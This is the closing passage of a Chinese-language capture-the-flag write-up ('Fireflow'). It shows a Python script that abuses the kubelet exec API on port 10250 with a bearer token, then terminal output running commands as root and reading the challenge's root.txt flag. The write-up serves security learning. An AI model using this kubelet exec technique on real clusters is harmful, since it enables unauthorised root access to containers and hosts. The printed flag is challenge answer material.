    args = "&".join(f"command={part}" for part in cmd_parts)
    url  = (f"wss://{NODE}:10250/exec/{NE_NS}/{NE_POD}/{NE_CNT}"
            f"?output=1&error=1&{args}")

    async with websockets.connect(
        url, ssl=ctx,
        additional_headers={"Authorization": f"Bearer {TOKEN}"},
        subprotocols=["v4.channel.k8s.io"],
        open_timeout=10
    ) as ws:
        try:
            while True:
                data = await asyncio.wait_for(ws.recv(), timeout=5)
                if isinstance(data, bytes) and len(data) > 1:
                    sys.stdout.write(data[1:].decode("utf-8", errors="replace"))
                    sys.stdout.flush()
        except (asyncio.TimeoutError, websockets.exceptions.ConnectionClosed):
            pass

asyncio.run(ws_exec(COMMAND.split()))
EOF
```

那这个脚本去以root的身份运行命令：

```bash
mcp@mcp-server-54464cb475-29ztf:/tmp$ python3 okk.py "ls /root"
{"metadata":{},"status":"Success"}mcp@mcp-server-54464cb475-29ztf:/tmp$ python3 okk.py "ls -la /root"
total 8
drwx------    2 root     root          4096 May 12 15:28 .
drwxr-xr-x    1 root     root          4096 Aug 13 08:43 ..
{"metadata":{},"status":"Success"}mcp@mcp-server-54464cb475-29ztf:/tmp$ python3 okk.py "cat /host/root/root/root.txt"
b692069601ecd00f5ca52cef39ec56b5
{"metadata":{},"status":"Success"}mcp@mcp-server-54464cb475-29ztf:/tmp$
```

## 总结

总体难度还是有的，考察编码能力和对于kube和mcp的理解，还有api那一块，就是及其考察对于业务的理解。

[Fireflow](https://grrchmy.cn/2026/08/14/fireflow/)
<https://grrchmy.cn/2026/08/14/fireflow/>

作者
:   清屿

发布于
:   2026年8月14日

更新于
:   2026年8月14日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
